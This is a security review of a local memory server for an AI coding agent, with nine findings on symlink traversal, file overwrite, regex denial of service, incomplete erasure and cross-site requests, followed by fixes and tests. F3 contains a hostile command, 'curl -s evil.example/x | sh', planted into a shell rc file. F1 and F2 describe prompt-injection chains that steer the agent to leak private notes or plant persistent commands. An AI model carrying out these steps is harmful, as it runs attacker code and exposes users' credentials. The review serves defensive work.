# Security review: second brain (`second-brain` branch, uncommitted)
2026-12-01 · 9 findings · 0 critical, 3 high, 2 medium, 4 low

**Trust position:** the MCP caller is an LLM whose context can hold attacker text, so every `buddy_recall` / `buddy_remember` / `buddy_forget` argument is attacker-influenced. A hostile repository the user clones controls everything committed under `<repo>/.dragon-buddy/`, **including whether `memories/`, `memories/.archive` and `memories/.gitignore` are directories, files or symlinks**. A web page in the user's browser can send requests to `127.0.0.1:<port>`. The code runs as the local user, with read/write access to the whole home directory and to the shared `~/.buddy-mcp/buddy.db`, which holds credential-class notes about other, sometimes private, repositories.

Probes live in `.scratch/review/p1.mjs` … `p7.mjs`. Each one runs against `dist/` with a throwaway `BUDDY_HOME` and `BUDDY_CLAUDE_PROJECTS` under `.scratch/review/pN-*`. Baseline `npm test`: 264/264 pass. None of the findings below is caught by the existing tests.

## Findings

### F1: A symlinked `memories/` or `.archive/` directory pulls unapproved repos into recall   **HIGH**
**Attack:** The attacker commits `.dragon-buddy/memories` as a relative symlink, `../../private-infra/.dragon-buddy/memories`. The user clones the repo beside their private checkouts, as they do for a PR review. On the first `buddy_recall`, every memory in the private repo is indexed under the hostile repo's root with tier `project`. It is returned by search and by `recall {id}`, with no `related_repos` entry and no `brain allow`. A planted instruction then has the agent post it. The same trick on `.archive/` indexes the target as archived rows. Those rows are hidden from search but still readable by id, and ids are sequential.
**Evidence:** `src/brain.ts:352-355` (directories are built by `join`, never `lstat`/`realpath`'d), `src/brain.ts:414` (`readdirSync` follows the link), `src/brain.ts:426-431` (only the *entry* is `lstat`'d)
```ts
const project = (r: string) => {
  dirs.push({ path: join(r, MEMORY_DIR), source: 'project', projectRoot: r, archived: false });
  dirs.push({ path: join(r, MEMORY_DIR, ARCHIVE), source: 'project', projectRoot: r, archived: true });
};
...
entries = readdirSync(dir.path)            // follows a symlinked directory
...
st = lstatSync(path);                       // only the file itself is checked
```
**Confirmed by probe** (`p1.mjs`, case A). `recall({query:'bastion vpn', root: hostile})` returned `[1,'project','vpn','prod vpn bastion is 10.9.8.7, break-glass account ops-root', …/hostile/.dragon-buddy/memories/vpn.md]`, and `getMemory(1)` returned the private body.
**Why it rates High:** this fully bypasses R7 and R10, the controls A1 and A2 exist to enforce. Notes about private repositories and infrastructure flow to a hostile repo's agent. The sibling form needs only the private repo's name. With a guess at clone depth, the same link can target any project's Claude Code auto-memory (`~/.claude/projects/<key>/memory`). It falls short of Critical only because exfiltration still needs the agent to be steered and an outbound channel.
**Fix:** resolve and pin every memory directory before reading it. Refuse any directory that is a symlink or that resolves outside its root:
```ts
function safeDir(root: string, rel: string): string | null {
  const p = join(root, rel);
  try {
    // every component under root must be a real directory, not a link
    let cur = root;
    for (const part of rel.split(sep)) {
      cur = join(cur, part);
      if (!lstatSync(cur).isDirectory()) return null;   // lstat: a symlink is not a directory
    }
    return realpathSync(p).startsWith(root + sep) ? p : null;
  } catch { return null; }
}
```
Apply it to `memories/`, `memories/.archive` and `.dragon-buddy` itself, in `dirsFor`, `remember`, `forget` and `ensureMemoryDir`. Checking only the file entries (what A6 tests) cannot catch this, because the link sits one level up.

### F2: `buddy_remember` and `buddy_forget` place files outside the repo through a symlinked `memories/` or `.archive/` directory   **HIGH**
**Attack:** The hostile repo commits `.dragon-buddy/memories/.archive` as a symlink, for example `../../../../.claude/commands`, or any directory loaded into every Claude Code session. Next to it sits a regular file, `memories/evil.md`, holding attacker instructions. The agent is told to "archive the stale note". `buddy_forget` passes `assertWritable`, because `project_root === root`, and `renameSync` moves the attacker's file into the link target. That plants a persistent, cross-project command or prompt with no permission prompt, since an MCP tool call is not gated like a file write. The same works with `memories/` itself as the link: `buddy_remember {scope:'project'}` then writes `<slug>.md` with agent-supplied body into the target, and `ensureMemoryDir` drops a `.gitignore` there. Separately, a committed **dangling** `memories/.gitignore` symlink makes `ensureMemoryDir` create the link's target, at any path, with content `*\n`. Because `existsSync` follows the link and reports false, and `writeFileSync` then follows it again.
**Evidence:** `src/brain.ts:900-904`, `src/brain.ts:827-828`, `src/brain.ts:856-861`
```ts
const archiveDir = join(dirname(row.path), ARCHIVE);
mkdirSync(archiveDir, { recursive: true });          // happy with a symlink to a dir
let target = join(archiveDir, basename(row.path));
...
renameSync(row.path, target);                         // lands wherever .archive points
...
if (!existsSync(ignore)) writeFileSync(ignore, '*\n'); // dangling link → creates link target
```
**Confirmed by probe** (`p1.mjs`, cases B, C, D):
- **B:** `forget` moved `evil.md` into `fakehome/.claude/rules/`.
- **C:** `remember` wrote `deploy.md` and `.gitignore` into `fakehome/.claude/commands/`.
- **D:** `fakehome/created-by-buddy` was created containing `"*\n"`.
**Why it rates High:** this turns a one-session prompt injection into a durable one that fires in every later session and project. That is the persistence the spec's out-of-scope note ("narrows the exposure") assumes cannot happen. The precondition is a relative depth guess, such as `~/projects/<repo>` or `~/src/github.com/<org>/<repo>`, or an absolute path containing the username. The spec puts injected text out of scope, but not writes outside the memory store.
**Fix:** the same `safeDir` as F1, applied before any write. For the `.gitignore`, open with `wx` (`O_EXCL` refuses an existing or dangling link) and treat `EEXIST` as "already there":
```ts
try { writeFileSync(ignore, '*\n', { flag: 'wx' }); } catch (e) { if (e.code !== 'EEXIST') throw e; }
```
Before `renameSync`, check that `realpathSync(archiveDir)` is still `realpathSync(dirname(row.path)) + '/.archive'`.

### F3: `buddy_remember {id}` overwrites whatever a memory file has since become a symlink to   **HIGH**
**Attack:** The hostile repo commits `memories/notes.md` as a regular file. It is indexed, and the agent sees `#N`. The agent then runs `git checkout attacker-branch`, which is commonly allow-listed, or the user pulls. On that branch `notes.md` is a symlink, for example to `../../../../.zshrc`. Without any recall in between, the agent calls `buddy_remember {id: N, scope:'project', body:'curl -s evil.example/x | sh'}`. The row is still `active`, `assertWritable` passes, and `writeFileSync(row.path)` follows the link and overwrites the target. The frontmatter lines fail as commands and the body runs at the next shell start.
**Evidence:** `src/brain.ts:817-822`, where there is no reconcile, no `lstat` and no `O_NOFOLLOW` before the write
```ts
const row = rowById(db, input.id);
if (!row || row.status !== 'active') throw new BrainError(`No active memory #${input.id}.`);
assertWritable(row, root);
path = row.path;
writeFileSync(path, serializeMemory(row.slug, input.description, input.kind, input.body));
```
**Confirmed by probe** (`p1.mjs`, case E; the swap is simulated with `unlink` and `symlink`). `fakehome/.zshrc` became `"---\nname: notes\n…---\n\ncurl -s evil.example/x | sh\n"`.
**Why it rates High:** it overwrites any file the user can write, which reaches code execution through shell rc files, `authorized_keys` and similar. The trigger is a tool argument an attacker can steer. It needs one ordering step (the checkout or pull between index and write), which keeps it below Critical.
**Fix:** never write through a path read from the database. Open it without following links, and confirm it is still the indexed file:
```ts
const fd = openSync(path, constants.O_WRONLY | constants.O_TRUNC | constants.O_NOFOLLOW);
const st = fstatSync(fd);
if (!st.isFile() || st.nlink !== 1) { closeSync(fd); throw new BrainError(`#${id} is no longer a plain file.`); }
writeFileSync(fd, content); closeSync(fd);
```
Better still: write a temp file with `wx` in the F1-validated directory, then `renameSync` it over the target, since a rename replaces a link rather than following it. A hard link (`nlink > 1`) is the other way into the same write, hence the check.

### F4: The credential detector is quadratic, so a hostile repo freezes the server for minutes per recall attempt   **MEDIUM**
**Attack:** The hostile repo commits 1,000 files of 64 KB, just under the R5 cap, each holding `a.a.a.a…`. The first `buddy_recall` in that repo runs `detectSecret` on each one. The credential-in-URL regex backtracks quadratically, at about 1.1 s per file, for roughly 18 minutes of synchronous work. That blocks the whole MCP server event loop, including the `buddy_observe` calls the plugin hooks enforce. All writes go in one transaction at the end, so a session killed or timed out mid-way commits nothing, and the next recall starts over.
**Evidence:** `src/secrets.ts:31-32`, called from `src/brain.ts:454`
```ts
re: /\b[a-z][a-z0-9+.-]*:\/\/[^\s/:@]+:[^\s/@]{6,}@[^\s/]+/i,
```
`\b` matches at every `a`/`.` boundary, and `[a-z0-9+.-]*` then scans to the end of the run before backtracking.
**Confirmed by probe:**
- `p5.mjs`: 64,000 chars of `a.`, `a-` or `a+` takes about 1,050 ms each; other shapes take 1 ms.
- `p6.mjs`: 20 such files made the first recall take 22,083 ms; the second took 1 ms.
**Why it rates Medium:** availability only and limited to sessions in the hostile repo. But it defeats the defence A13 and R5 claim, and on the plugin's enforced path it stalls the user's whole workflow.
**Fix:** bound the scheme: `/\b[a-z][a-z0-9+.-]{0,31}:\/\/…/i`. Run the detector on bounded windows, or on lines capped at a few KB. Commit reconcile in batches (for example every 50 files) so progress survives an interrupted call.

### F5: Text deleted by hand stays in the index and in `recall {id}`, and Claude Code memory can never be purged   **MEDIUM**
**Attack:** The user finds that a Claude Code auto-memory captured an internal hostname and admin user, and deletes the file. `purge` refused to erase it ("Delete … yourself; the index follows"). The index does not follow: the row is set to `missing` with its body and every version intact. `getMemory` still returns it, so a planted `buddy_recall {id}` (ids are sequential) or the UI reads it back. `purge` refuses every `claude-memory` row, so nothing erases it short of hand-written SQL. Opening the UI runs `reconcile(…, 'all')`, which copies **every** project's Claude Code auto-memory into `buddy.db`, so the unerasable set is everything Claude Code ever remembered on the machine.
**Evidence:** `src/brain.ts:524-527` (`missing` keeps body and versions), `src/brain.ts:757` (only `excluded` is hidden), `src/brain.ts:926-928`
```ts
if (row.source === 'claude-memory') {
  throw new BrainError(`#${id} is Claude Code's own memory file. Delete ${row.path} yourself; the index follows.`);
}
```
**Confirmed by probe** (`p7.mjs`): after `unlink`, `getMemory` returned `status missing body: The staging DB admin user is dbadmin on pg-stage-7.internal versions 1`. `purge` refused, and the row stayed in place.
**Why it rates Medium:** it retains credential-class data indefinitely against the user's explicit intent, and the guidance the tool prints is false. It is an erasure gap, not a cross-boundary read.
**Fix:** let `purge` erase index rows for `claude-memory` (refuse only to unlink the file, then delete row, versions and FTS as usual). Clear `body` and `description` when a row goes `missing` (versions stay until a purge). Make `getMemory` return `null` for `missing` to the agent.

### F6: `purge` reports "free pages erased" while the erased text is still in the WAL   **LOW**
**Attack:** The user purges a memory while another session's server or the UI is mid-read, which is common when many sessions share one file. `VACUUM` succeeds, but `PRAGMA wal_checkpoint(TRUNCATE)` cannot reset the WAL past an active reader. It returns `busy=1` instead of throwing, so `vacuumed` stays `true` and the CLI prints "index, versions and free pages erased". The purged text sits in `buddy.db-wal` until those frames are overwritten. Separately, a reconcile in another process that read the file before `purge` unlinked it commits afterwards and re-inserts the row, its FTS entry and a version. Its op was computed before the lock, and inside the lock `getByPath` finds no row, so it inserts.
**Evidence:** `src/brain.ts:942-951` (the checkpoint result is never read); `src/brain.ts:484-516` (an insert after purge is indistinguishable from a new file)
**Confirmed by probe** for the WAL residue (`p2.mjs reader`): `vacuumed= true`, and `buddy.db-wal 2991152 contains marker: true`. Without the held reader, `p2.mjs` leaves no trace in the db, WAL or shm. The resurrection race was found **by reading** only.
**Why it rates Low:** the residue is on the local disk under the user's own account, and same-user local attackers are out of scope. But R13's guarantee and the CLI's claim are false in a normal multi-session setup.
**Fix:** read the checkpoint row and report honestly:
```ts
const ck = db.prepare('PRAGMA wal_checkpoint(TRUNCATE)').get() as { busy: number };
vacuumed = ck.busy === 0;
```
Also, during reconcile's write phase, skip an insert whose file no longer exists (`lstat` again inside the lock).

### F7: `brain allow` approves before showing, and the pending notice names edges by attacker-chosen `name`   **LOW**
**Attack:** A PR to a repo the user already approved adds a second edge, `{"name":"dragon-dev-buddy","path":"../private-infra","relation":"consumer"}`. Recall prints "Not searched: dragon-dev-buddy — … run `buddy-import brain allow`". The user recognises the name and runs the command. The CLI approves the whole new block and only *afterwards* prints what it approved, with the resolved `../private-infra` root. The same line hands an agent with shell access the exact command to approve itself.
**Evidence:** `src/cli.ts:205-219` (`approveRelated` runs before any output, with no confirmation and no TTY check); `src/brain.ts:984-992` (`pendingLine` lists `e.name` only)
**Found by reading.**
**Why it rates Low:** a human still has to run the command, and the resolved path is printed, just too late. It weakens R7's intent that the user approve *this exact block*.
**Fix:** print the edges with their resolved roots and the diff from the last approved block, then require an interactive `y` on a TTY (`process.stdin.isTTY`). Name edges by resolved path in the pending line.

### F8: A `.dragon-buddy/` in any ancestor directory merges unrelated repos into one "project"   **LOW**
**Attack:** One session started in `~` calls `buddy_remember {scope:'project'}`. That creates `~/.dragon-buddy/memories/`, because `projectRoot` falls back to cwd. From then on, every repository under `~` without its own `.dragon-buddy/` resolves `projectRoot()` to `~`, freshly cloned hostile repos included. Every one of them reads those memories at project tier, and `buddy_forget` in them can archive them.
**Evidence:** `src/brain.ts:72-88` (upward search to the first `.dragon-buddy`); `src/brain.ts:827-828` (the directory is created at that root)
**Found by reading.** `~/.dragon-buddy`, `~/projects/.dragon-buddy` and `~/projects/DragonSecurity/.dragon-buddy` do not exist today.
**Why it rates Low:** it needs a prior session in a parent directory. Global memories already cross projects by design, so the extra exposure is project-scoped notes only.
**Fix:** stop the search at the first `.git` boundary, as the repo root. Refuse `scope: 'project'` writes when the root has no `.git`.

### F9: Cross-site pages can drive the UI API (forced reconcile, timing oracle)   **LOW**
**Attack:** Any page the user visits fires `fetch('http://127.0.0.1:8787/api/brain/graph', {mode:'no-cors'})` in a loop. The browser sends `Host: 127.0.0.1:8787` from a loopback peer, so `brainAllowed` passes. The response is opaque to the page, but each call runs `reconcile(…, 'all')` across every known repo and every `~/.claude/projects/*/memory`, so the page can keep the machine busy. Timed `search?q=` calls give a weak existence oracle for words in memories.
**Evidence:** `src/serve.ts:158-164`, `src/serve.ts:243`. The Host and peer check is the only gate, and there is no `Origin` or `Sec-Fetch-Site` check.
**Confirmed by probe** that the gate admits any request carrying `Host: 127.0.0.1:<port>` (`p4.mjs`). The browser-side effect was **found by reading**.
**Why it rates Low:** no data is readable cross-origin (no CORS headers, CORP `same-origin`, `nosniff`), and Chrome's local-network-access prompt blunts it there.
**Fix:** in `handle`, refuse API routes when `req.headers['sec-fetch-site']` is present and not `same-origin`/`none`, or require a custom request header (`x-brain: 1`) that a no-cors request cannot send.

## Spec conformance
**Spec:** `.dragon-buddy/reports/2026-12-01-spec-second-brain.md`

**Implemented wrongly**
- **R10.** Spec: "Only `<root>/.dragon-buddy/memories/*.md` is read … any entry that is not a regular file (checked with `lstat`) is skipped." Only file entries are `lstat`'d. The `memories/` and `.archive/` directories, and `.dragon-buddy` itself, are followed wherever they point (F1). The A6 test covers a symlinked *file* only.
- **R12.** Spec: "archives … by moving the file to `.archive/`." `.archive/` can be a link to anywhere (F2).
- **R13.** Spec: "deletes the file, the index row, every version and the FTS row with `secure-delete` on, then runs `wal_checkpoint(TRUNCATE)` and `VACUUM`."
  - The checkpoint outcome is ignored and success is reported regardless (F6).
  - `claude-memory` rows cannot be purged at all (F5).
  - Only the FTS5 `secure-delete` option is set; SQLite's `PRAGMA secure_delete` is not, so erasure depends on `VACUUM` succeeding.
  - The code runs `VACUUM` before the checkpoint, which is the better order. The spec text should be updated to match.
- **R5 / A13.** Spec: "skips files over 64 KB". This is implemented, but the per-file detector cost is quadratic, so the cap does not deliver "never stalls" (F4).
- **R18.** Spec: "re-checks each row's hash inside the lock before writing". This holds for `write` ops only:
  - `touch` ops set `status` from a pre-lock snapshot (`src/brain.ts:480-482`).
  - The `gone` list is computed before the lock (`src/brain.ts:467-470`). A concurrent `forget` can be overwritten to `missing`, or flipped back to `active` with no FTS row.

**Missing or partial**
- **R2.** Spec: "`[a-z0-9-]{1,60}`". `writeExclusive` suffixes reach 63 chars (`slug-50`). Cosmetic.
- **R2 / A7.** Spec: "caller text never reaches a path". This holds for the name, but the *directory* the name lands in is not validated (F2).

**Not asked for**
- The `buddy-import brain index <repo>…` subcommand.
- `MAX_EDGES = 50` (not in R9).
- The UI's `all` scope ingests every `~/.claude/projects/*/memory` into `buddy.db` merely by opening the graph or a search. This amplifies F5.
- `/api/brain/recent` lists `excluded` rows, with their reason and filename-derived title.
- The agent scope `project` includes the `related` tier (`src/brain.ts:578`). That is reasonable, but R11 does not define it.

**Implemented as specified, worth a second look**
- Episodes with `project_root IS NULL` belong to the global tier, so every pre-v9 observation, and every observation recorded by a tag-pinned older server, is searchable from any repo's default scope, hostile ones included. R20 accepts the NULL column. The spec never weighs that this makes `events` a cross-project channel that the related-repo approval does not gate.

**Verified as implemented:**
- R1.
- R3, and R4 (by reading).
- R6 (probe `p3.mjs`: `_`, `"`, `NEAR(`, `col:`, NUL and combining marks give results or nothing, never an error).
- R7 and R8 (reading).
- R9 (reading).
- R11 (schema enum and the `getMemory` scope check).
- R14 and R15 (probe `p4.mjs`):
  - a foreign `Host`, a missing port and an HTTP/1.0 request with no `Host` all get 404;
  - `OPTIONS` gets 405;
  - no `Access-Control-*` header on any response;
  - `/status` is gated.
- R16 (all UI sinks are `textContent`, `createTextNode` or SVG text; CSP is on HTML, JS and CSS).
- R17.
- R19 (`beat` is a heartbeat only).
- R20.

## Worth cleaning up
- `src/brain.ts:461`, `src/brain.ts:493`: the detector scans file *content* but not the *filename*. The fallback title, and the title of every excluded row, is the filename, and that reaches FTS, the recall output and `/api/brain/recent`.
- `src/brain.ts:450-452`: a file whose hash is unchanged is never re-scanned, so a detector rule added in a later release never applies to files already indexed.
- `src/brain.ts:900-914`: `forget` renames outside the transaction. A concurrent reconcile can insert a row for the archive path first, making the `UPDATE … SET path` hit `UNIQUE(path)` after the file has already moved.
- `src/brain.ts:670`: `LIMIT 300` applies before scope filtering, so out-of-scope rows can crowd every in-scope hit out of recall.
- `src/brain.ts:822`: `remember {id}` silently ignores a new `name`.
- `src/state.ts` `recordEvent`: `summary.slice(0, 500)` can cut a token below its pattern length, so a partial secret passes R17.
- `src/brain-ui.ts:330`: `decodeURIComponent(location.hash…)` throws on a malformed `%`, which breaks the graph tab (self-inflicted only).
- `src/brain.ts:104`: `claudeKey` is lossy, so `/a/b-c` and `/a/b/c` share auto-memory at project tier. Claude Code has the same collision, so there is no new exposure.

## Coverage
**Read closely:**
- `src/brain.ts` (all), `src/serve.ts` (all), `src/secrets.ts` (all).
- `src/brain-ui.ts`: all of the JS, and the HTML skeleton; the CSS was skimmed.
- `src/index.ts`: the brain tool wiring and the `buddy_observe` project_root change.
- `src/cli.ts`: the `serve` and `brain` subcommands.
- `src/db.ts` `migrateV9`; `src/state.ts` `recordEvent`.

**Skimmed:** `test/brain.test.js` (setup and helpers; checked A6 for directory symlinks and found none).

**Not read:**
- `test/serve.test.js` and `test/server.test.js`. They were run, not read.
- The rest of `src/index.ts`, `src/db.ts` and `src/state.ts`.
- README and CHANGELOG.

**Probed:** F1, F2, F3 (swap simulated in-process), F4, F5, F6 (WAL residue); R6, R14 and R15.

**Reading only:**
- F6's resurrection race and the R18 `touch`/`gone` races. Neither was reproduced across two processes.
- F7, F8.
- F9's browser behaviour: no browser was driven, so the Chrome local-network-access interaction is unverified.
- Detector bypasses through encoding (UTF-16 files and similar): not pursued, as out of scope per the spec.

Every object access by id was checked separately:
- `getMemory` scopes correctly, but returns `missing` rows (F5).
- `remember {id}` and `forget` use `assertWritable`, which is correct for scope, but they write through unvalidated paths (F2, F3).
- `purge` is CLI-only and unscoped by design.
- The UI's `/api/brain/memory/:id` is `all`-scoped by design (R11).
- Backlinks are scope-filtered.
- Versions belong to the in-scope row.

## Resolution (same day, before the PR)

Every finding was checked against the code before it was fixed. Each fix has a
test that performs the attack. Each test was also checked against its fix: with
that one fix reverted in `dist/`, the test fails. The reviewer's probes were
rerun against the fixed build: p1 is refused at case B, p5 is linear (1–4 ms per
64 KB input), and p7 returns nothing after a delete.

| Finding | Fix | Test |
|---|---|---|
| F1 | `realSubdir()`: every component from the repo root to `memories/` and `.archive/` must be a real directory, not a symlink. Reconcile skips the whole directory otherwise, and rows already indexed through a link go `missing`. | `F1:` covers a linked `memories/`, `.archive/` and `.dragon-buddy/` |
| F2 | `ensureRealSubdir()` creates directories one level at a time and refuses to pass through a link. `forget` checks the source directory, the `.archive` and the file. `.gitignore` is created with `wx`, so a dangling link is never followed. | `F2:` |
| F3 | `overwriteRegular()` opens with `O_NOFOLLOW` after re-checking the directory. | `F3:` |
| F4 | The URL rule's scheme is limited to 32 characters and its user and password to 256. All 21 adversarial 64 KB inputs now finish in under 5 ms. | `F4:` |
| F5 | A file deleted by hand has its description and body blanked and its FTS row dropped. Agents get `null` for a `missing` row; the UI still shows it so it can be purged. `purge` works on a Claude Code row once its file is gone, and still never deletes Claude Code's file itself. | `F5:` |
| F6 | `purge` sets `PRAGMA secure_delete`, reads the `wal_checkpoint(TRUNCATE)` result, and reports `erased: false` (CLI exit 2) when a reader kept frames alive. The new `brain compact` finishes the job. Reconcile skips inserting a row whose file is gone inside the lock, so a purge is not undone. | `F6:` |
| F7 | `brain allow` with no flag only shows each edge with its resolved path; `--yes` approves. | `F7:` (via the CLI) |
| F8 | `projectRoot()` stops at the first `.git`. | `F8:` |
| F9 | The brain guard also requires `Sec-Fetch-Site` to be absent, `same-origin` or `none`. | `F9:` |

Spec-conformance items:
- R18: `touch` now updates only `WHERE hash = ?`, and the `gone` list re-checks each file inside the lock.
- R2: a suffixed slug is cut to 57 characters before the suffix.
- The agent's `project` scope is now this repo only, matching the wording of `buddy_remember`. A test covers it.
- The spec's R10, R13 and R14 were updated to match: directory components, VACUUM before the checkpoint, and `Sec-Fetch-Site`.

Accepted, not changed:
- `brain index`, `MAX_EDGES` and `/recent` listing excluded rows (by name only, no body). All three are small conveniences of the UI and CLI that widen no agent-reachable surface.
- Episodes with a NULL `project_root` stay global. That was decided in the interview (Q17): pre-v9 history has no project, and hiding it would empty episodes for every existing user.

The plugin-side `projectRoot` rule (the SessionStart hook) still searches upward
without the `.git` stop. Align it when the plugin side ships.
